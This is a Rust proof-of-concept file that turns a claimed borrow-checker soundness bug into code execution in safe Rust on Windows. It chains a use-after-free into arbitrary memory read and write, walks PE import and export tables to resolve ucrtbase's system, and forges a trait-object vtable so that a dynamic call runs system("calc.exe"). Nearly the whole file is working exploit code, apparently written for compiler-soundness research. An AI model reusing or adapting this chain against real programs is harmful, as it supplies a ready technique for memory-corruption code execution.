// Safe-Rust RCE PoC built on the borrowck UAF from soundness-lab
// (repros/13_stale_replace_overlap.rs, rust-lang/rust#160525).
//
// Chain:
//   1. `alias` is a &mut to a dead array slot (#160525), so mem::replace reads
//      the stale Box<u64> value into `old` (dangling Box) and writes a fresh
//      Box into the slot.
//   2. The freed 8-byte chunk is reused by `Box::new(inner)` (outer Box<Box<u64>>,
//      same 16-byte Windows heap bucket). `old` overlaps the outer box and can
//      rewrite its inner pointer -> arbitrary u64 read/write via `**victim`.
//   3. Safe PE parsing (imports + exports) over arbitrary read finds the base of
//      ucrtbase.dll and the address of `system`.
//   4. Overwrite a stack `Box<dyn Runner>` fat pointer: data -> "calc.exe\0",
//      vtable -> fake vtable whose method slot is `system`. Dynamic dispatch
//      calls system(cmd) with RCX = data pointer.
//
// No `unsafe` anywhere. Windows x64, rustc 1.99.0 (bug still present).
#![forbid(unsafe_code)]

use std::ffi::CString;
use std::mem;

struct ArbRw {
    /// Dangling Box<u64> pointing to the chunk reused by `victim`'s outer box.
    old: Box<u64>,
    /// Outer allocation lives at the freed chunk; its inner pointer is read/written via `old`.
    victim: Box<Box<u64>>,
}

impl ArbRw {
    fn new() -> Self {
        let replacement = Box::new(0u64);
        let inner = Box::new(0x1122334455667788u64);

        let mut arr = [[Box::new(0x1111111111111111u64)]];
        // Borrowck bug #160525: `arr` is moved out and dropped in the index
        // expression, yet `arr[0][..]` is still treated as a live place.
        let alias = &mut arr[0][{ let [row] = arr; drop(row); 0 }];
        let old = mem::replace(alias, replacement);

        // Allocate the outer Box<Box<u64>> after the free: HeapAlloc reuses the
        // just-freed 16-byte bucket, so `old` now aliases `victim`'s pointer field.
        let victim = Box::new(inner);
        Self { old, victim }
    }

    #[inline(never)]
    fn read64(&mut self, addr: usize) -> u64 {
        *self.old = addr as u64;
        let v = std::hint::black_box(&mut self.victim);
        let inner: &mut Box<u64> = &mut **v;
        **inner
    }

    #[inline(never)]
    fn write64(&mut self, addr: usize, val: u64) {
        *self.old = addr as u64;
        let v = std::hint::black_box(&mut self.victim);
        let inner: &mut Box<u64> = &mut **v;
        **inner = val;
    }

    fn read_u8(&mut self, addr: usize) -> u8 {
        let base = addr & !7;
        let v = self.read64(base);
        ((v >> ((addr & 7) * 8)) & 0xff) as u8
    }

    fn read_u16(&mut self, addr: usize) -> u16 {
        self.read_u8(addr) as u16 | ((self.read_u8(addr + 1) as u16) << 8)
    }

    fn read_u32(&mut self, addr: usize) -> u32 {
        let mut v = 0u32;
        for i in 0..4 {
            v |= (self.read_u8(addr + i) as u32) << (i * 8);
        }
        v
    }

    fn read_u64(&mut self, addr: usize) -> u64 {
        let mut v = 0u64;
        for i in 0..8 {
            v |= (self.read_u8(addr + i) as u64) << (i * 8);
        }
        v
    }

    fn read_cstr(&mut self, addr: usize, max: usize) -> String {
        let mut out = Vec::new();
        for i in 0..max {
            let b = self.read_u8(addr + i);
            if b == 0 {
                break;
            }
            out.push(b);
        }
        String::from_utf8_lossy(&out).into_owned()
    }
}

#[inline(never)]
fn anchor() -> u64 {
    std::hint::black_box(0x1234)
}

/// Walk down 64 KiB-aligned boundaries until the PE "MZ" signature is found.
fn find_module_base(arb: &mut ArbRw, addr: usize) -> usize {
    let mut base = addr & !0xFFFF;
    for _ in 0..0x400 {
        if arb.read_u16(base) == 0x5A4D {
            return base;
        }
        base = base.checked_sub(0x10000).expect("module base not found");
    }
    panic!("module base not found for {:#x}", addr);
}

struct PeInfo {
    import_rva: usize,
    import_size: usize,
    data_dirs: usize,
}

fn pe_info(arb: &mut ArbRw, base: usize) -> PeInfo {
    assert_eq!(arb.read_u16(base), 0x5A4D, "no MZ");
    let lfanew = arb.read_u32(base + 0x3C) as usize;
    let nt = base + lfanew;
    assert_eq!(arb.read_u32(nt), 0x0000_4550, "no PE");
    let opt = nt + 24;
    let magic = arb.read_u16(opt);
    let data_dirs = if magic == 0x20B { opt + 112 } else { opt + 96 };
    let import_rva = arb.read_u32(data_dirs + 8) as usize;
    let import_size = arb.read_u32(data_dirs + 12) as usize;
    PeInfo { import_rva, import_size, data_dirs }
}

struct Import {
    dll: String,
    func: usize,
}

fn parse_imports(arb: &mut ArbRw, base: usize) -> Vec<Import> {
    let info = pe_info(arb, base);
    let mut out = Vec::new();
    if info.import_rva == 0 {
        return out;
    }
    let mut desc = base + info.import_rva;
    let end = desc + info.import_size;
    while desc < end {
        let oft = arb.read_u32(desc) as usize;
        let name_rva = arb.read_u32(desc + 12) as usize;
        let ft = arb.read_u32(desc + 16) as usize;
        if name_rva == 0 && ft == 0 {
            break;
        }
        let dll = arb.read_cstr(base + name_rva, 64);
        let mut i = 0usize;
        loop {
            let thunk_rva = if oft != 0 {
                arb.read_u32(base + oft + i * 8) as usize
            } else {
                arb.read_u32(base + ft + i * 8) as usize
            };
            if thunk_rva == 0 {
                break;
            }
            let func = arb.read_u64(base + ft + i * 8) as usize;
            out.push(Import { dll: dll.clone(), func });
            i += 1;
            if i > 10000 {
                break;
            }
        }
        desc += 20;
    }
    out
}

fn find_export(arb: &mut ArbRw, base: usize, want: &str) -> Option<usize> {
    let info = pe_info(arb, base);
    let exp_rva = arb.read_u32(info.data_dirs) as usize;
    let exp_size = arb.read_u32(info.data_dirs + 4) as usize;
    if exp_rva == 0 {
        return None;
    }
    let exp = base + exp_rva;
    let num_names = arb.read_u32(exp + 0x18) as usize;
    let funcs = base + arb.read_u32(exp + 0x1C) as usize;
    let names = base + arb.read_u32(exp + 0x20) as usize;
    let ords = base + arb.read_u32(exp + 0x24) as usize;
    for i in 0..num_names {
        let name_rva = arb.read_u32(names + i * 4) as usize;
        if arb.read_cstr(base + name_rva, 128) == want {
            let ord = arb.read_u16(ords + i * 2) as usize;
            let func_rva = arb.read_u32(funcs + ord * 4) as usize;
            if func_rva >= exp_rva && func_rva < exp_rva + exp_size {
                return None; // forwarded export: not needed here
            }
            return Some(base + func_rva);
        }
    }
    None
}

trait Runner {
    fn run(&self) -> i32;
}

struct Real;

impl Runner for Real {
    fn run(&self) -> i32 {
        println!("[real run]");
        12345
    }
}

/// Keep dynamic dispatch alive: never inlined, opaque receiver.
#[inline(never)]
fn invoke(r: &mut Box<dyn Runner>) -> i32 {
    r.run()
}

fn main() {
    // --- 1. UAF -> overlapping Box -> arbitrary read/write -------------------
    let mut arb = ArbRw::new();

    let marker = std::hint::black_box(0xCAFEBABE_12345678u64);
    let marker_addr = &marker as *const u64 as usize;
    assert_eq!(arb.read_u64(marker_addr), 0xCAFEBABE_12345678);
    arb.write64(marker_addr, 0xDEADBEEF_0BADF00D);
    assert_eq!(marker, 0xDEADBEEF_0BADF00D);

    // --- 2. Resolve ucrtbase!system via PE parsing ---------------------------
    let anchor_fn: fn() -> u64 = anchor;
    let anchor_addr = anchor_fn as usize;
    let exe_base = find_module_base(&mut arb, anchor_addr);
    println!("[+] exe base:  {exe_base:#x}");

    let imports = parse_imports(&mut arb, exe_base);
    let mut dll_names: Vec<String> = Vec::new();
    for imp in &imports {
        if !dll_names.contains(&imp.dll) {
            dll_names.push(imp.dll.clone());
        }
    }
    println!("[+] imports:   {} entries from {dll_names:?}", imports.len());

    let mut bases: Vec<usize> = Vec::new();
    let mut system_addr = 0usize;
    for imp in &imports {
        if imp.func == 0 {
            continue;
        }
        let mb = find_module_base(&mut arb, imp.func);
        if !bases.contains(&mb) {
            bases.push(mb);
            if let Some(sys) = find_export(&mut arb, mb, "system") {
                println!("[+] system:    {sys:#x} (module {mb:#x})");
                system_addr = sys;
            }
        }
    }
    assert_ne!(system_addr, 0, "system export not found");
    println!("[+] modules:   {:x?}", bases);

    // --- 3. Overwrite fat pointer of Box<dyn Runner> -------------------------
    let mut runner: Box<dyn Runner> = Box::new(Real);
    let obj_addr = &mut runner as *mut Box<dyn Runner> as usize;
    let vtable = arb.read_u64(obj_addr + 8) as usize;
    println!("[+] vtable:    {vtable:#x} (method slot = {:#x})", arb.read_u64(vtable + 24));

    let cmd = CString::new("calc.exe").unwrap();
    let cmd_ptr = cmd.as_ptr() as usize;

    // Vtable layout for a single-method trait:
    // [0] drop_in_place, [1] size, [2] align, [3] run.
    let mut fake_vtable: Vec<u64> = vec![0u64; 8];
    fake_vtable[3] = system_addr as u64;
    let fake_ptr = fake_vtable.as_ptr() as usize;

    arb.write64(obj_addr, cmd_ptr as u64);      // data pointer -> "calc.exe\0"
    arb.write64(obj_addr + 8, fake_ptr as u64); // vtable -> fake_vtable

    // --- 4. Call system("calc.exe") through dynamic dispatch -----------------
    let r = std::hint::black_box(&mut runner);
    let ret = invoke(r);
    println!("[+] system(\"calc.exe\") returned {ret}");

    // Do not drop objects whose pointers were corrupted (avoids double free).
    mem::forget(runner);
    mem::forget(arb);
}
